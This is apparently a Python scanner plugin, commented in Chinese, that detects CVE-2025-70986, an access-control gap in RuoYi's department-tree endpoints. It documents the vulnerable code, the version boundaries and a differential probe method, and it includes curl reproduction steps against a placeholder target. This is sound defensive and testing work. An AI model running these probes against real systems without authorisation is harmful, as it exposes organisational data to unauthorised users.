# -*- coding: utf-8 -*-
"""CVE-2025-70986：RuoYi 部门树未授权访问（GET /system/dept/selectDeptTree、treeData）

漏洞
====
RuoYi 4.8.0 及更早版本的 `SysDeptController.selectDeptTree`（部门树页面）与
`treeDataExcludeChild`（部门树 JSON 数据接口）**没有任何 `@RequiresPermissions` 注解**
——任意已登录用户（无论角色/权限）都能访问：

    漏洞版（<=4.8.0）：
        @GetMapping(value = { "/selectDeptTree/{deptId}", "/selectDeptTree/{deptId}/{excludeId}" })
        public String selectDeptTree(@PathVariable("deptId") Long deptId, ...)   // 无权限注解
        {
            mmap.put("dept", deptService.selectDeptById(deptId));   // 渲染目标部门信息
            return prefix + "/tree";
        }

    修复版（>=4.8.2）：
        @RequiresPermissions("system:dept:list")                     // ← 新增
        @GetMapping(value = { "/selectDeptTree/{deptId}", ... })
        public String selectDeptTree(...)
        // 同批补齐的还有 treeData/{excludeId} 与某个 POST 方法（system:dept:add）

影响：普通用户可越权查看组织架构（部门名称、层级、编号），为后续定向攻击提供地图。

关于版本归属（与 CVE 标注不一致，以源码与实测为准）
====================================================
CVE-2025-70986 标注「影响 v4.8.2」，但实测 **4.8.2 与 4.8.3 的源码里该注解已存在**
（4.8.0 与 4.8.2 的源码 diff 中可见是本批新增）。即：修复落在 4.8.2 这一版，
CVE 标注的应是「上报时测试的最新版本」。实测边界：
  - v4.7.8 / v4.8.0：无注解，普通账号可访问部门树接口 → 漏洞
  - v4.8.2 / v4.8.3：有注解，Shiro 拒绝（RuoYi - 403 权限页）→ 安全
  - v4.8.1 未实测，按修复落点推断为受影响
关于权限等级：NVD 标 PR:N（无需权限），实测**需要已登录的低权账号**
（未认证请求一律 302 → 登录页），按实测标注 PR:L。

判定方式（差分，且不依赖猜中有效部门 id）
==========================================
修复版被拒时返回的也是 **HTTP 200 + 403 页面**（RuoYi 把 403 渲染成 200），
状态码无区分度。实测发现一个更稳的差分形态——**无效部门编号**（如 0）：

  | 响应形态             | 漏洞版（<=4.8.0）      | 修复版（>=4.8.2）      |
  |----------------------|------------------------|------------------------|
  | treeData/0           | 200 JSON（业务层执行） | 200 + RuoYi-403 权限页 |
  | selectDeptTree/0     | 500 JSON（执行后 NPE） | 200 + RuoYi-403 权限页 |
  | 未认证（基线）       | 302 → 登录页           | 302 → 登录页           |

即：漏洞版的业务层在**无权限下照样执行**（能拿到数据则更佳）；修复版在进入业务层
之前就被权限门拦下。两个探针都未命中权限门 ⇒ 缺少权限注解 ⇒ CONFIRMED。
若恰好命中有效部门，还能直接给出泄露的部门名称作为强证据。
"""

import json
import re

from common.logger import get_logger
from common.models import STATUS_CONFIRMED, STATUS_SAFE, STATUS_UNKNOWN, ScanResult, UnknownReason
from config import settings
from core.http import join_url
from core.login_chain import isolated_auth_session
from core.lowpriv import resolve_surface_account
from lib.colors import no, ok
from lib.matcher import is_missing_resource_page
from lib.output import emit
from plugins.base import PluginBase

logger = get_logger(__name__)

# 修复版 Shiro 权限拒绝页的稳定标记（<title>RuoYi - 403</title>）
DENIED_MARKER = "RuoYi - 403"
# 部门树页面的稳定标记（已核实 4 个版本模板一致：ztree 相关引用各 3 处）
TREE_PAGE_MARKER = 'id="treeName"'
# 取值与检测用同一属性集合（id/name 任一，且容忍 value 前有其他属性）：
# 只锚定 name= 会与上面的 id= 标记耦合——模板变体只渲染 id= 时取值静默返回 None
TREE_NAME_RE = re.compile(r'(?:id|name)="treeName"[^>]*value="([^"]*)"')
# 登录页标记（会话失效守卫）
LOGIN_PAGE_MARKER = "登录若依系统"
# 前后端分离版（RuoYi-Vue）的权限拒绝不是单机版 Thymeleaf 的 "RuoYi - 403" 页面，
# 而是 HTTP 200 + {"msg":"没有权限，请联系管理员授权","code":403}。
# 只认 HTML 标记会让分离版永远「未命中权限门」→ 把「权限注解已生效」误判成 CONFIRMED
# （实测 2026-10-29 R6：RuoYi-Vue 3.9.2 的 SysDeptController 明确带
#  @PreAuthorize("@ss.hasPermi('system:dept:list')")，插件却判了越权）。
JSON_DENIED_RE = re.compile(r'"code"\s*:\s*403\b')
# 分离版的「认证失败」统一 JSON（HTTP 200 + {"msg":"请求访问：...，认证失败，无法访问系统资源","code":401}）：
# 说明探针会话没生效，**不是**权限门拦截，必须按 UNKNOWN 处理（否则会把失效会话当成「已被拒绝」）
AUTH_FAIL_RE = re.compile(r'"code"\s*:\s*401\b|认证失败|无法访问系统资源')


class Cve202570986SelectDeptTreePlugin(PluginBase):
    """部门树未授权访问检测（CVE-2025-70986）"""

    name = "部门树越权访问"
    cve = "CVE-2025-70986"
    cve_published = "2026-01-23"
    source = "NVD"
    severity = "medium"
    category = "vuln"
    description = "RuoYi <=4.8.0 的部门树接口无权限注解，普通用户可越权查看组织架构"
    # D2: 影响版本（实测：4.7.8/4.8.0 无注解；4.8.2/4.8.3 已修）
    # 注意：运算符与版本号之间不能有空格（version_in_range 的正则会静默跳过带空格的条件）
    affected_versions = ">=4.0,<=4.8.0"
    # D12: CVSS v3.1 —— 按实测标注 PR:L（NVD 标 PR:N，与「需已登录」的实测不符）
    cvss_vector = "CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:L/I:N/A:N"
    compliance = "等保2.0:8.1.3;OWASP:A01:2021"
    fix = "升级至 RuoYi 4.8.2+（官方已在 selectDeptTree/treeData 上补 system:dept:list 权限注解）"
    fix_detail = (
        "【升级方案】升级到 RuoYi 4.8.2 或更高版本\n"
        "【代码修复】给 SysDeptController.selectDeptTree / treeDataExcludeChild 补 @RequiresPermissions('system:dept:list')\n"
        "【权限收敛】清理普通角色多余的 system:dept:* 权限（官方种子角色即带全套部门权限）\n"
        "【合规】等保2.0 8.1.3 访问控制"
    )
    reproduce = (
        "# 1. 用一个**没有** system:dept:list 权限的普通账号登录取会话\n"
        "curl -c c.txt -X POST 'http://target/login' -d 'username=lowpriv&password=***&validateCode=***'\n"
        "\n"
        "# 2. 访问部门树接口（deptId 取任意值即可：无效 id 也能区分——漏洞版业务层 500，修复版 403 页）\n"
        'curl -b c.txt -i "http://target/system/dept/treeData/0"\n'
        "\n"
        "# 预期（漏洞版）：HTTP 200 + JSON（业务层执行，可能直接返回部门数据）\n"
        "# 预期（修复版）：HTTP 200 + RuoYi - 403 权限页"
    )

    def _missing_credentials(self) -> ScanResult:
        """缺少显式低权账号：测不了，返回 UNKNOWN（绝不返回 SAFE）。"""
        return ScanResult(
            kind="info",
            name=self.name,
            status=STATUS_UNKNOWN,
            evidence=(
                "缺少低权账号，需 --surface-account user:pass 提供，无法判定越权"
                "（该验证需要一个没有 system:dept:list 权限的普通账号）"
            ),
            unknown_reason=UnknownReason.NO_LOWPRIV.value,
            fix=(
                "创建一个普通角色账号（不要用 admin），不授予 system:dept:list；"
                "然后以 --surface-account 用户名:口令 重新扫描"
            ),
        )

    def verify(self, target, session):
        """在**独立会话**中做差分验证

        判定**不依赖猜中有效部门 id**：无效 id（如 0）在漏洞版上会让业务层执行并抛 NPE，
        在修复版上则被 Shiro 权限门先拦下——两种形态截然不同（见模块 docstring 的对照表）。

        @param target: 目标站点根 URL
        @param session: 共享 HTTP 会话（本插件不使用——需鉴权，必须隔离）
        @return: ScanResult —— 业务层无权限执行为 CONFIRMED；被权限门拦截为 SAFE；形态不定为 UNKNOWN
        """
        creds = resolve_surface_account(session)
        if not creds:
            return self._missing_credentials()
        low_user, low_pass = creds
        with isolated_auth_session(
            target,
            low_user,
            low_pass,
            timeout=settings.RuoYiAuth.TIMEOUT,
            parent=session,
        ) as (sess, ok_login, reason):
            if not ok_login:
                hint = "（该验证需要低权限账号，不是 admin）" if reason != "captcha" else ""
                # 只返回 UNKNOWN，不再预先 emit「不存在」结论行（避免同插件两条矛盾结论）
                return ScanResult(
                    kind="info",
                    name=self.name,
                    status=STATUS_UNKNOWN,
                    evidence=f"低权账号 {low_user} 登录失败：{reason}{hint}",
                    unknown_reason=UnknownReason.NO_LOWPRIV.value,
                )

            url_data = join_url(target, "/system/dept/treeData/0")
            url_page = join_url(target, "/system/dept/selectDeptTree/0")

            # 未认证基线：接口应要求登录（若匿名也能拿到部门数据，属更严重问题，记入证据）
            # 复用父会话的代理/限速配置，但 cookie 为空；避免 --proxy 下匿名基线直连
            anon = session.anonymous()
            anon_bodies = []
            try:
                # 两条请求分开捕获：一条失败不得丢弃另一条的结果；失败须留痕，
                # 否则报告会把「未测到」误读为「匿名访问不可行」
                for u in (url_data, url_page):
                    try:
                        anon_bodies.append(anon.get(u).text or "")
                    except Exception as e:
                        logger.warning("匿名基线请求失败 %s：%s", u, e)
            finally:
                anon.close()
            anon_open = any(self._extract_leaked_depts(b) for b in anon_bodies)

            # 低权账号（无 system:dept:list）的两个探针
            try:
                r_data = sess.get(url_data)
                r_page = sess.get(url_page)
            except Exception as e:
                emit(no("部门树越权访问（请求异常）"))
                return ScanResult(
                    kind="info",
                    name=self.name,
                    status=STATUS_UNKNOWN,
                    url=url_data,
                    evidence=f"请求异常：{e}",
                    unknown_reason=UnknownReason.UNREACHABLE.value,
                )
            bodies = {"treeData": r_data.text or "", "selectDeptTree": r_page.text or ""}

            # 三道前置守卫（端点缺失 / 会话失效 / 全被拒）合并到 _precheck_guards，
            # 既保证判定顺序不变，也避免 verify() 变成巨函数
            guard, denied = self._precheck_guards(url_data, r_data, r_page, bodies, low_user)
            if guard is not None:
                return guard
            if any(denied.values()):
                # 一个被拦一个没拦：形态矛盾，不能贸然下结论
                emit(no("部门树越权访问（响应形态矛盾）"))
                return ScanResult(
                    kind="info",
                    name=self.name,
                    status=STATUS_UNKNOWN,
                    url=url_data,
                    evidence=f"两个探针一个被权限页拦截、一个未拦截（{denied}），形态矛盾，不予判定",
                    unknown_reason=UnknownReason.INSUFFICIENT_EVIDENCE.value,
                )

            # 正向证据守卫：CONFIRMED 必须先看到「业务层确实执行」的正面形态——
            # treeData 能解析为 JSON（list/dict），或部门树页面渲染出 treeName 表单。
            # 否则（空响应体、代理/WAF 拦截页、软 404、非若依应用）即便没有权限门标记，
            # 也不足以证明缺少权限注解，按契约归 UNKNOWN，避免误报
            if not self._is_json_body(bodies["treeData"]) and TREE_PAGE_MARKER not in bodies["selectDeptTree"]:
                emit(no("部门树越权访问（响应无预期业务形态）"))
                return ScanResult(
                    kind="info",
                    name=self.name,
                    status=STATUS_UNKNOWN,
                    url=url_data,
                    evidence=(
                        "两个探针均未呈现预期业务形态（treeData 非 JSON、selectDeptTree 未渲染部门树），"
                        f"无法证明业务层执行：treeData {len(bodies['treeData'])} 字节、"
                        f"selectDeptTree {len(bodies['selectDeptTree'])} 字节"
                    ),
                    unknown_reason=UnknownReason.INSUFFICIENT_EVIDENCE.value,
                )

            # 全部未命中权限门 ⇒ 业务层在无权限下执行 ⇒ 缺少权限注解
            leaked = self._extract_leaked_depts(bodies["treeData"])
            tree_name = self._rendered_dept_name(bodies["selectDeptTree"])
            select_status = int(getattr(r_page, "status_code", 0) or 0)
            # 业务层执行的正向证据：treeData 返回合法 JSON，或 selectDeptTree
            # 在无权限下抛出 500（R4 实测：treeData=[]、selectDeptTree=500 JSON NPE）。
            # 后者是模块 docstring 记录的「漏洞版业务层执行后 NPE」签名，不是端点缺失。
            business_executed = self._is_json_body(bodies["treeData"]) or (
                select_status == 500 and self._is_json_body(bodies["selectDeptTree"])
            )
            if leaked:
                detail = f"泄露 {len(leaked)} 个部门，样例：" + "、".join(str(n) for _, n in leaked[:3])
            elif tree_name:
                detail = f"部门树页面渲染出部门名称「{tree_name}」"
            else:
                detail = (
                    f"业务层在无权限下仍执行（treeData 返回 {len(bodies['treeData'])} 字节 JSON、"
                    f"selectDeptTree 返回 HTTP {select_status} {len(bodies['selectDeptTree'])} 字节）"
                )
            extra_note = "；未认证请求同样可读取（匿名暴露，更严重）" if anon_open else ""
            # P1-0b 修订：数据行不是必要条件。CVE-2025-70986 的本质是「接口缺少
            # 权限注解、业务层被执行」；低权账号被数据权限过滤后返回 [] 同样成立
            # （R4 实测 treeData=[] + selectDeptTree=500 NPE）。只有两个探针都没有
            # 业务执行形态时才退回 UNKNOWN，避免把「无数据」误判成 SAFE。
            #
            # N1–N8 审计（2026-12-07）再修订：`treeData=[]`（**空数组**）不能单独
            # 支撑 CONFIRMED，见 _empty_tree_unknown 的说明。
            empty_result = self._empty_tree_unknown(bodies, url_data, low_user, select_status, leaked, tree_name)
            if empty_result is not None:
                return empty_result
            if not business_executed:
                emit(no("部门树越权访问（无业务执行形态，不能证明越权）"))
                return ScanResult(
                    kind="info",
                    name=self.name,
                    status=STATUS_UNKNOWN,
                    url=url_data,
                    evidence=(
                        f"低权账号 {low_user} 登录成功，但两个探针均无业务执行形态"
                        f"（treeData {len(bodies['treeData'])} 字节、"
                        f"selectDeptTree HTTP {select_status} {len(bodies['selectDeptTree'])} 字节）"
                    ),
                    unknown_reason=UnknownReason.INSUFFICIENT_EVIDENCE.value,
                )
            emit(ok("存在部门树越权访问（无权限账号可读取组织架构）"))
            return ScanResult(
                kind="vuln",
                name=self.name,
                severity=self.severity,
                status=STATUS_CONFIRMED,
                url=url_data,
                evidence=(
                    f"低权账号 {low_user} 登录成功；无 system:dept:list 权限访问部门树接口"
                    f"未被权限门拦截：{detail}；未认证基线则被重定向到登录页{extra_note}"
                    f"⇒ selectDeptTree/treeData 缺少权限注解"
                ),
                fix=self.fix,
                extra={
                    "vuln_type": "auth",
                    "plugin_name": "cve_2025_70986_select_dept_tree",
                    "cve": self.cve,
                    "leaked_depts": [n for _, n in leaked] if leaked else [],
                },
            )

    # ── 辅助 ────────────────────────────────────────────────────

    def _precheck_guards(self, url_data, r_data, r_page, bodies, low_user):
        """三道前置守卫：端点缺失 / 会话失效 / 两个探针均被权限门拒绝

        顺序不能变：先排除「端点不存在」，再排除「会话丢了」，最后才是「被权限拦」。
        任一步判错都会把不可判定情形写成 CONFIRMED 或 SAFE。

        Returns:
            (ScanResult|None, denied_dict)：第一项命中守卫的结果（None=三道都通过），
            第二项是「两个探针是否被权限门拒绝」的按探针字典，供调用方判形态矛盾。
        """
        # 端点缺失守卫：探针 404 说明目标根本没有该端点（非若依站点 / 该版本无此路径）。
        # 差分的两个分支——「业务层在无权限下执行」与「被权限门拦下」——此时一个都不成立，
        # 属不可判定情形，按铁律返回 UNKNOWN。
        # 缺这道守卫时，任何不含 403 标记的响应（如 Whitelabel 404 页）都会落进
        # 「全部未命中权限门」分支被判成 CONFIRMED——实测签名靶场未实现该端点即触发假阳性。
        # 端点缺失有两种形态：显式 404；以及若依（Spring Boot 4 / Vue 版）对
        # 不存在的路径返回 HTTP 200 + {"msg":"No static resource ...","code":500}。
        # 后者若只按 404 判断会漏过守卫 → 直接落进「未命中权限门」被判 CONFIRMED。
        denied = {k: (DENIED_MARKER in b) or bool(JSON_DENIED_RE.search(b)) for k, b in bodies.items()}
        missing = [
            label
            for label, resp in (("treeData", r_data), ("selectDeptTree", r_page))
            if getattr(resp, "status_code", 0) == 404 or is_missing_resource_page(getattr(resp, "text", "") or "")
        ]
        if missing:
            emit(no(f"部门树越权访问（端点不存在：{'、'.join(missing)}）"))
            return ScanResult(
                kind="info",
                name=self.name,
                status=STATUS_UNKNOWN,
                url=url_data,
                evidence=(
                    f"探针 {'、'.join(missing)} 返回 404，目标未暴露部门树端点，"
                    f"无法区分「业务层无权限执行」与「端点不存在」，不予判定"
                ),
                unknown_reason=UnknownReason.ENDPOINT_ABSENT.value,
            ), denied

        # 会话失效守卫：响应是登录页、或是分离版的「认证失败」JSON，说明认证态丢了，不能据此判定
        if any(LOGIN_PAGE_MARKER in b or AUTH_FAIL_RE.search(b) for b in bodies.values()):
            emit(no("部门树越权访问（会话失效，响应为登录页）"))
            return ScanResult(
                kind="info",
                name=self.name,
                status=STATUS_UNKNOWN,
                url=url_data,
                evidence="低权请求返回登录页，会话未生效，不予判定",
                unknown_reason=UnknownReason.AUTH_WALL.value,
            ), denied

        if all(denied.values()):
            emit(no("不存在部门树越权访问"))
            return ScanResult(
                kind="info",
                name=self.name,
                status=STATUS_SAFE,
                url=url_data,
                evidence=(
                    f"无 system:dept:list 权限的账号 {low_user} 访问 "
                    f"treeData 与 selectDeptTree 均被拒（403：单机版为 RuoYi - 403 权限页，"
                    f"分离版为 JSON code=403）⇒ 权限注解已生效"
                ),
            ), denied
        return None, denied

    def _empty_tree_unknown(self, bodies, url_data, low_user, select_status, leaked, tree_name):
        """空列表守卫：treeData 返回 `[]` 时不得判 CONFIRMED

        N1–N8 审计（2026-12-07）新增。空列表既可能是「权限生效后数据被过滤」，
        也可能是「部门表本就为空」，与靶场判定纪律「200 空列表只能记 UNKNOWN」
        一致。N4/N6/N7/N8 四站曾因 `treeData=[]`（自述"2 字节 JSON"）各报 1 条误报。

        Returns:
            ScanResult(UNKNOWN)——命中空列表且无其它证据；
            None——未命中，调用方继续原有判定。
        """
        if not self._is_json_body(bodies["treeData"]):
            return None
        if self._json_has_items(bodies["treeData"]):
            return None
        if leaked or tree_name:
            return None
        npe_probe = select_status == 500 and self._is_json_body(bodies["selectDeptTree"])
        emit(no("部门树越权访问（空列表，不能证明越权）"))
        return ScanResult(
            kind="info",
            name=self.name,
            status=STATUS_UNKNOWN,
            url=url_data,
            evidence=(
                f"低权账号 {low_user} 登录成功，接口未被权限门拦截，但 treeData 返回空列表"
                f"（{len(bodies['treeData'])} 字节）"
                + ("、selectDeptTree 500" if npe_probe else "")
                + "；空数据无法区分「权限生效后过滤」与「越权但无数据」，判 UNKNOWN"
            ),
            unknown_reason=UnknownReason.INSUFFICIENT_EVIDENCE.value,
        )

    @staticmethod
    def _is_json_body(body):
        """响应是否为合法 JSON 对象/数组（业务层执行的正向形态证据）"""
        try:
            return isinstance(json.loads(body or ""), (list, dict))
        except Exception:
            return False

    @staticmethod
    def _json_has_items(body):
        """JSON 是否承载了实际条目（空数组/空对象返回 False）

        空列表只能证明「接口存在且业务层被执行」，不能证明「越权读到了数据」。
        """
        try:
            data = json.loads(body or "")
        except Exception:
            return False
        if isinstance(data, (list, dict)):
            return len(data) > 0
        return False

    @staticmethod
    def _extract_leaked_depts(body):
        """从 treeData 的 JSON 里提取部门 (id, name) 列表；非 JSON/无数据返回 []"""
        try:
            data = json.loads(body or "")
        except Exception:
            return []
        if not isinstance(data, list):
            return []
        out = []
        for item in data:
            if isinstance(item, dict) and item.get("name"):
                out.append((item.get("id"), str(item.get("name"))))
        return out

    @staticmethod
    def _rendered_dept_name(body):
        """若响应是渲染成功的部门树页，返回其中的部门名称；否则 None"""
        if TREE_PAGE_MARKER not in (body or ""):
            return None
        m = TREE_NAME_RE.search(body)
        value = (m.group(1) or "").strip() if m else ""
        return value or None
